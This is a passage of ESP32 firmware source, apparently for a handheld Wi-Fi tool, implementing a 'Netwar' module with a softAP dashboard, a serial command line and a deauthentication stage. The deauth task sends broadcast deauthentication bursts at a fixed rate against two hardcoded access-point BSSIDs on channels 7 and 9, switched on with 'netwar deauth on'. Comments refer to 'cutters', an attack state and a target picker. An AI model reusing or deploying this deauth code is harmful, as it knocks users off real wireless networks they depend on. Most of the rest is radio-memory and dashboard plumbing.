                if (deauthBroadcastBurst(NW_DEAUTH_BSSID_7, 7, NETWAR_DEAUTH_REASON, 1))
                    s_dSent[0]++;
                else
                    s_dFail[0]++;
            }
            if (ch9) {
                if (deauthBroadcastBurst(NW_DEAUTH_BSSID_9, 9, NETWAR_DEAUTH_REASON, 1))
                    s_dSent[1]++;
                else
                    s_dFail[1]++;
            }
            vTaskDelay(pdMS_TO_TICKS(1000 / NETWAR_DEAUTH_PPS));
        }
        if (millis() - lastLog > 5000) {
            lastLog = millis();
            Serial.printf("[NETWAR] deauth reason=%d ch7 fa:92:bf:6d:b8:40 sent=%lu fail=%lu "
                          "ch9 fa:92:bf:6d:b5:e2 sent=%lu fail=%lu held=%lu radio-ch=%d\n",
                          NETWAR_DEAUTH_REASON, s_dSent[0], s_dFail[0], s_dSent[1], s_dFail[1],
                          s_dHeld, (int)s_radioCh);
        }
    }
    s_dtask = nullptr;
    vTaskDelete(nullptr);
}

bool netwarDeauthStart() {
    if (s_deauth) return true;
    // The board is APSTA while the dashboard is up: the softAP keeps serving
    // the page and this stage injects frames on the station side. If the radio
    // pool cannot hold both, the dashboard is stopped and STA-only is retried.
    bool hadDash = netwarDashboardRunning();
    // One radio, one job. With the dashboard up the AP, its DHCP/DNS and the
    // page leave ~8.8 KB internal DRAM (~4 KB once a page client joins), while
    // this stage needs a 3 KB task plus the frame builder - measured: every run
    // with the dashboard up either refused on the radio-memory check or reset
    // the board mid-burst, and a reset takes the page down with it. The stage
    // is therefore refused while the dashboard runs; `netwar off` first and the
    // dashboard is not endangered.
    if (hadDash) {
        Serial.println("[NETWAR] deauth needs the dashboard off (one radio, ~8 KB DRAM) - page kept");
        return false;
    }
    // Without a dashboard there is still a floor: the task stack and its printf
    // must fit, or the allocation panics.
    unsigned freeNow = (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL);
    if (freeNow < NETWAR_DEAUTH_MIN_FREE) {
        Serial.printf("[NETWAR] deauth refused: internal free %u < %u\n", freeNow,
                      (unsigned)NETWAR_DEAUTH_MIN_FREE);
        return false;
    }
    // With the dashboard up the radio is never reset here: WIFI_OFF drops the
    // softAP and the station link, i.e. the page the user is looking at. A
    // dashboard that cannot also hold this stage keeps serving instead.
    if (!wifiEnsureRadioMem()) {
        if (hadDash) {
            Serial.println("[NETWAR] deauth ERR no radio memory - dashboard kept");
            return false;
        }
        WiFi.disconnect(true);
        WiFi.mode(WIFI_OFF);
        vTaskDelay(pdMS_TO_TICKS(200));
    }
    if (!wifiEnsureRadioMem()) return false;
    WiFi.mode(hadDash && s_ap ? WIFI_AP_STA : WIFI_STA);
    vTaskDelay(pdMS_TO_TICKS(100));
    // Publish the radio state here, on the caller's stack: the task below polls
    // this instead of touching the Wi-Fi stack itself.
    s_radioCh = WiFi.channel();
    s_radioOk = s_staUp ? (WiFi.status() == WL_CONNECTED) : s_ap;
    s_dSent[0] = s_dSent[1] = 0;
    s_dFail[0] = s_dFail[1] = 0;
    s_deauth = true;
    if (xTaskCreate(nwDeauthTask, "netwar_deauth", 3072, nullptr, 2, &s_dtask) != pdPASS) {
        s_deauth = false;
        if (hadDash) {
            // Keep the dashboard and retry at a smaller stack: the page is the
            // user's only link to the board, so it is never stopped for this.
            Serial.println("[NETWAR] deauth task did not fit with the AP - retry at 2 KB, dashboard kept");
            s_deauth = true;
            if (xTaskCreate(nwDeauthTask, "netwar_deauth", 2048, nullptr, 2, &s_dtask) != pdPASS) {
                s_deauth = false;
                Serial.println("[NETWAR] deauth did not start - dashboard kept");
            }
        }
        return s_deauth;
    }
    return true;
}

void netwarDeauthStop() {
    if (!s_deauth) return;
    s_deauth = false;
    for (int i = 0; i < 20 && s_dtask; i++) vTaskDelay(pdMS_TO_TICKS(50));
}

String netwarDeauthStatusLine() {
    return String("NETWAR DEAUTH ") + (s_deauth ? "ON" : "OFF") +
           " ch7=fa:92:bf:6d:b8:40 sent=" + String(s_dSent[0]) + " fail=" + String(s_dFail[0]) +
           " ch9=fa:92:bf:6d:b5:e2 sent=" + String(s_dSent[1]) + " fail=" + String(s_dFail[1]) +
           " held=" + String(s_dHeld) + " radio-ch=" + String((int)s_radioCh) +
           " reason=" + String(NETWAR_DEAUTH_REASON) + " pps=" + String(NETWAR_DEAUTH_PPS);
}

// ---------------------------------------------------------------------------
// start / stop
// ---------------------------------------------------------------------------

String netwarDashboardUrl() {
    if (!s_running) return "http://10.42.0.1/";
    if (s_ap) return "http://" + WiFi.softAPIP().toString() + "/";
    return "http://" + WiFi.localIP().toString() + "/";
}

bool netwarDashboardRunning() { return s_running; }

bool netwarDashboardStart() {
    if (s_running) return true;

    // Only demand the Wi-Fi *bring-up* budget when the radio is actually off.
    // A station that is already associated has paid that cost; the old blanket
    // check then refused Netwar at 25.8 KB free internal / 12.2 KB DMA, which
    // is exactly the "Netwar does nothing / crashes on the T-Embed" report.
    // A picker launch comes straight out of a scan, so the driver is already
    // initialised (mode STA) even though disconnect() left the link down: the
    // join reuses the scan's buffers, and testing the 15 KB needed for a fresh
    // esp_wifi_init refused this exact flow at 9.7 KB contiguous DMA with
    // "Dashboard failed: not enough Wi-Fi memory". Skip the bring-up test when
    // the radio is up and let the join itself report a real failure.
    // esp_netif and the default event loop must exist before the AP netif is
    // created, or the DHCP server comes up "started" but never answers. The
    // station paths call this through their connect helpers; an AP-only launch
    // never does, which is why the AP had no DHCP after row 295.
    ensureWifiPlatform();

    // AP-only request: the page is for a phone joined to this board's own AP,
    // so the station is dropped instead of joined. With a station link the
    // softAP and the page cannot both fit the ~23 KB internal pool (row 295),
    // which is why the AP is not raised beside a station.
    // AP-only by design. AP+STA on this board leaves the internal DMA pool at
    // 8 bytes (measured row 300), so DHCP and the lobby datagram can never
    // work beside a station link. The board now only hosts the AP/page; the
    // laptop is on USB and relays Start/Stop to the cutters on the home Wi-Fi.
    s_apOnly = true;
    bool apOnly = true;
    s_pickValid = false;

    bool radioOn = WiFi.getMode() != WIFI_MODE_NULL;
    if (WiFi.status() != WL_CONNECTED) {
        if (!radioOn && !apOnly && !wifiEnsureRadioMem()) {
            s_lastMsg = "not enough Wi-Fi memory";
            return false;
        }
    } else {
        (void)wifiEnsureRadioMem();
    }

    s_id = nwMac();
    if (apOnly) {
        // Do NOT tear the driver down here. WiFi.mode(WIFI_AP) below switches
        // the radio itself; a disconnect() on a not-yet-initialised driver plus
        // an explicit WIFI_OFF left the AP's DHCP server reporting STARTED but
        // never offering a lease (phone and laptop both stayed at 0.0.0.0).
        s_staUp = false;
    } else if (s_pickValid) {
        // The menu flow picked a network: join exactly that one. The serial
        // `netwar on` path has no picker and keeps the old known-network sweep.
        s_pickValid = false;
        WiFi.mode(WIFI_STA);
        if (WiFi.status() == WL_CONNECTED && WiFi.SSID() == s_pickSsid) {
            s_staUp = true;
        } else {
            WiFi.disconnect(true, true);
            vTaskDelay(pdMS_TO_TICKS(150));
            s_staUp = _connectToWifiNetwork(s_pickSsid, s_pickPass, s_pickCh, s_pickBssid);
            if (!s_staUp) s_staUp = WiFi.isConnected();
        }
        if (!s_staUp) {
            s_lastMsg = "could not join " + s_pickSsid;
            return false;
        }
        Serial.println("Netwar target: " + s_pickSsid + " " + WiFi.localIP().toString());
    } else {
        s_staUp = wifiConnecttoKnownNet();
    }

    // Row 295 skipped the AP beside a station link because the async page
    // server then used too much of the ~14 KB left by softAP. This server is
    // synchronous and streams in 512-byte chunks, so AP+STA is tried first
    // and STA-only is the fallback if the dashboard task does not fit.
    unsigned freeInt = (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL);
    // The AP is the way in for a phone that is not on this Wi-Fi. The iPhone
    // field report was exactly this: no SSID in its scan because the board had
    // a station link and skipped the AP. Always try it now, beside the station
    // link when one exists; the synchronous page server below is small enough
    // to fit where the old async one was not. If it truly does not fit, the
    // station page is kept rather than failing the whole dashboard.
    s_ap = true;
    {
        WiFi.mode(s_staUp ? WIFI_AP_STA : WIFI_AP);

        IPAddress apIp(10, 42, 0, 1);
        uint8_t ch = s_staUp ? (uint8_t)WiFi.channel() : 6;
        // Two client slots, not one: a phone with a saved "Grandmas-biscuits"
        // profile auto-joins and held the only slot, so the next device (an
        // iPhone in the field report) was refused with "Unable to join this
        // network" while the page itself was fine. Every slot reserves driver
        // buffers out of the same internal DRAM, so two, not four.
        if (!WiFi.softAP(NETWAR_SSID, nwApPass().c_str(), ch, 0, 2)) {
            // No AP does not mean no dashboard: keep serving the page on the
            // station address instead of failing the whole start.
            Serial.printf("[NETWAR] softAP failed (free %u) - page on %s\n",
                          (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL),
                          s_staUp ? WiFi.localIP().toString().c_str() : "no Wi-Fi");
            s_ap = false;
            WiFi.mode(s_staUp ? WIFI_STA : WIFI_OFF);
        }
        // softAPConfig() stops the DHCPS, sets the AP address and starts it
        // again, so it runs after the AP config to leave the server started.
        if (s_ap && !WiFi.softAPConfig(apIp, apIp, IPAddress(255, 255, 255, 0))) {
            Serial.println("[NETWAR] softAPConfig failed - DHCP server may not lease");
        }
        if (s_ap) {
            // Cache the AP MAC here, on the caller's stack, and report the
            // channel the radio actually ended up on - the AP and the station
            // must share it, or the AP clients get a page while the station
            // link dies.
            unsigned a[6];
            s_apMacOk = sscanf(WiFi.softAPmacAddress().c_str(), "%x:%x:%x:%x:%x:%x", &a[0], &a[1],
                               &a[2], &a[3], &a[4], &a[5]) == 6;
            for (int i = 0; i < 6 && s_apMacOk; i++) s_apMac[i] = (uint8_t)a[i];
            Serial.printf("[NETWAR] softAP up on ch %d (asked %u) free internal %u\n",
                          (int)WiFi.channel(), (unsigned)ch,
                          (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL));
            // Captive DNS is deliberately not started yet: row 296 measured
            // that the DHCP server and a DNS socket in this task compete for
            // the same AP+STA memory, and DHCP must lease before a phone can
            // even resolve the portal name. It is started from the loop once
            // a client has a lease (nwDnsMaybeStart).
            s_dnsStarted = false;
        }
    }
    if (!s_ap) {
        Serial.printf("[NETWAR] AP skipped (free internal %u) - page on %s\n",
                      freeInt, s_staUp ? WiFi.localIP().toString().c_str() : "no Wi-Fi");
    }

    // A plain `new` must not abort: on this board the internal heap can be as
    // low as ~14 KB once the station is up, and a failed allocation would call
    // the panic handler. nothrow gives us a null to report instead.
    s_http = new (std::nothrow) WiFiServer(80);
    if (!s_http) {
        s_lastMsg = "not enough RAM for dashboard";
        if (s_ap) {
            WiFi.softAPdisconnect(true);
            s_ap = false;
            WiFi.mode(s_staUp ? WIFI_STA : WIFI_OFF);
        }
        return false;
    }
    s_http->begin();
    s_http->setNoDelay(true);

    s_udp.begin(NETWAR_PORT);

    s_running = true;
    // 6 KB of task stack was the last allocation to fail on the T-Embed: after
    // softAP + DHCP + the DNS server the internal pool is ~10-15 KB, and the
    // 6 KB request did not fit, so `netwar on` reported "task failed" while
    // everything else had started. The loop is a 50 ms poll with small locals;
    // 3 KB is enough. Log the pool so a future failure is self-explanatory.
    Serial.printf("[NETWAR] internal free %u, largest %u before task\n",
                  (unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL),
                  (unsigned)heap_caps_get_largest_free_block(MALLOC_CAP_INTERNAL));
    BaseType_t ok = xTaskCreate(nwLoopTask, "netwar_dash", 4096, nullptr, 2, &s_task);
    if (ok != pdPASS && s_ap) {
        // AP + station + page can still be too much on a busy network. Drop
        // the AP and retry the task so the dashboard survives on the station
        // address instead of failing completely.
        Serial.println("[NETWAR] task did not fit with the AP - retrying STA-only");
        WiFi.softAPdisconnect(true);
        s_ap = false;
        s_dns.stop();
        WiFi.mode(s_staUp ? WIFI_STA : WIFI_OFF);
        ok = xTaskCreate(nwLoopTask, "netwar_dash", 4096, nullptr, 2, &s_task);
    }
    if (ok != pdPASS) {
        s_running = false;
        s_http->end();
        delete s_http;
        s_http = nullptr;
        s_udp.stop();
        s_dns.stop();
        if (s_ap) {
            WiFi.softAPdisconnect(true);
            s_ap = false;
            WiFi.mode(s_staUp ? WIFI_STA : WIFI_OFF);
        }
        s_lastMsg = "task failed (free " + String((unsigned)heap_caps_get_free_size(MALLOC_CAP_INTERNAL)) + ")";
        return false;
    }
    s_lastMsg = s_staUp
                    ? (s_ap ? String("station ") + WiFi.localIP().toString() + " + AP " NETWAR_SSID
                            : String("station ") + WiFi.localIP().toString())
                    : String("AP only " NETWAR_SSID);
    return true;
}

void netwarDashboardStop() {
    netwarDeauthStop();
    if (!s_running) return;
    if (s_standalone) nwStandaloneStop();
    s_running = false;
    if (s_task) {
        // the task deletes itself once it sees s_running == false
        for (int i = 0; i < 20 && s_task; i++) vTaskDelay(pdMS_TO_TICKS(50));
    }
    s_udp.stop();
    s_dns.stop();
    s_dnsStarted = false;
    s_apClientAt = 0;
    if (s_http) {
        s_http->end();
        delete s_http;
        s_http = nullptr;
    }
    s_ndev = 0;
    s_targetSsid = "";
    s_attack = false;
    s_standalone = false;
    s_pending = 0;
    s_hostCount = 0;
    s_lastMsg = "stopped";
    if (s_ap) {
        // The page server is gone, so the SSID must not stay up with nothing
        // behind it: `netwar off` is the documented way to stop the service.
        WiFi.softAPdisconnect(true);
        s_ap = false;
        s_apMacOk = false;
        WiFi.mode(s_staUp ? WIFI_STA : WIFI_OFF);
    }
}

String netwarDashboardStatusLine() {
    int all, mine, other;
    nwCounts(all, mine, other);
    return String("NETWAR DASHBOARD ") + (s_running ? "ON " : "OFF ") + netwarDashboardUrl() + " clients=" +
           String(WiFi.softAPgetStationNum()) + " lobby=" + String(s_ndev) + " all=" + String(all) +
           " mine=" + String(mine) + " other=" + String(other) + " ap=" + (s_ap ? "on" : "off") +
           " ssid=" NETWAR_SSID " pass=" + nwApPass() + (s_attack ? " ACTIVE" : " DISABLED");
}

// ---------------------------------------------------------------------------
// screen
// ---------------------------------------------------------------------------

static void nwDrawScreen() {
    drawMainBorderWithTitle("Netwar");
    int all, mine, other;
    nwCounts(all, mine, other);
    padprintln("DASHBOARD ON");
    padprintln(netwarDashboardUrl());
    padprintln("AP PASS " + nwApPass());
    padprintln("ALL " + String(all) + "  MINE " + String(mine) + "  OTHER " + String(other));
    padprintln("esp32 " + (s_staUp ? WiFi.localIP().toString() : WiFi.softAPIP().toString()) + " " +
               String(s_attack ? "ATTACK" : "READY") + " " + String(s_standalone ? s_hostCount : 0));
    int shown = 1;
    for (int i = 0; i < s_ndev && shown < 7; i++, shown++) {
        padprintln(s_devs[i].role + " " + s_devs[i].ip + " " + s_devs[i].state + " " +
                   String(s_devs[i].targets));
    }
    if (s_ndev > 6) padprintln("... +" + String(s_ndev - 6) + " more");
    padprintln("BACK keeps it on");
}

void netwarApp() {
    if (!netwarDashboardRunning()) {
        // AP only: no station scan, no target picker. The page is the board's
        // only job; the laptop is the cutter behind the USB relay.
        s_apOnly = true;
        if (!netwarDashboardStart()) {
            displayError("Dashboard failed:\n" + s_lastMsg, true);
            return;
        }
    }
    unsigned long last = 0;
    while (!check(EscPress)) {
        if (millis() - last > 500) {
            last = millis();
            nwDrawScreen();
        }
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    // leave the service running: the laptop asks for it over USB and the page
    // stays reachable; `netwar off` (or a reboot) stops it
    displayInfo("DASHBOARD ON\n" + netwarDashboardUrl(), true);
}

// ---------------------------------------------------------------------------
// serial CLI
// ---------------------------------------------------------------------------

#if !defined(LITE_VERSION)
uint32_t netwarCommandCallback(cmd *c) {
    Command cmd(c);
    String a = cmd.getArgument(0).getValue();
    a.trim();
    a.toLowerCase();
    String b = cmd.getArgument(1).getValue();
    b.trim();
    b.toLowerCase();
    String raw = cmd.getArgument(1).getValue();  // password: case matters
    raw.trim();
    if (a == "dashboard") a = b; // `netwar dashboard on`

    if (a == "" || a == "status") {
        serialDevice->println(netwarDashboardStatusLine());
        return true;
    }
    if (a == "on" || a == "start") {
        if (netwarDashboardStart())
            serialDevice->println(String("NETWAR DASHBOARD ON ") + netwarDashboardUrl());
        else
            serialDevice->println(String("NETWAR DASHBOARD ERR ") + s_lastMsg);
        return true;
    }
    if (a == "off" || a == "stop") {
        netwarDashboardStop();
        serialDevice->println("NETWAR DASHBOARD OFF");
        return true;
    }
    if (a == "ap-pass" || a == "appass") {
        if (raw == "") {
            serialDevice->println("NETWAR AP-PASS " + nwApPass());
            return true;
        }
        if (!nwSetApPass(raw)) {
            serialDevice->println("NETWAR AP-PASS ERR 8-63 characters");
            return false;
        }
        if (s_running) {  // the running AP keeps its old key until restarted
            bool wasApOnly = s_ap;
            netwarDashboardStop();
            s_apOnly = wasApOnly;
            netwarDashboardStart();
        }
        serialDevice->println("NETWAR AP-PASS SET " + nwApPass());
        return true;
    }
    if (a == "ap") {
        if (b == "on" || b == "start") {
            s_apOnly = true;
            if (s_running) netwarDashboardStop();
            if (netwarDashboardStart())
                serialDevice->println(String("NETWAR AP ON ") + netwarDashboardUrl() +
                                      " ssid=" NETWAR_SSID " pass=" + nwApPass());
            else
                serialDevice->println(String("NETWAR AP ERR ") + s_lastMsg);
            return true;
        }
        if (b == "off" || b == "stop") {
            netwarDashboardStop();
            if (s_ap) {
                WiFi.softAPdisconnect(true);
                s_ap = false;
                WiFi.mode(WIFI_OFF);
            }
            serialDevice->println("NETWAR AP OFF");
            return true;
        }
        serialDevice->println(String("NETWAR AP ") + (s_ap ? "ON " : "OFF ") +
                              (s_ap ? netwarDashboardUrl() : String("-")) +
                              " ssid=" NETWAR_SSID " pass=" + nwApPass());
        return true;
    }
    if (a == "deauth") {
        if (b == "" || b == "status") {
            serialDevice->println(netwarDeauthStatusLine());
            return true;
        }
        if (b == "on") {
            bool ok = netwarDeauthStart();
            serialDevice->println(ok ? netwarDeauthStatusLine()
                                     : String("NETWAR DEAUTH ERR no radio memory"));
            return ok;
        }
        if (b == "off") {
            netwarDeauthStop();
            serialDevice->println("NETWAR DEAUTH OFF");
            return true;
        }
        serialDevice->println("NETWAR DEAUTH ERR unknown action (on|off|status)");
        return false;
    }
    serialDevice->println("NETWAR DASHBOARD ERR unknown action (on|off|status|ap|deauth|ap-pass)");
    return false;
}
#endif

void createNetwarCommands(SimpleCLI *cli) {
#if !defined(LITE_VERSION)
    Command cmd = cli->addCommand("netwar", netwarCommandCallback);
    cmd.addPosArg("action", "status");
    cmd.addPosArg("value", "");
#endif
}
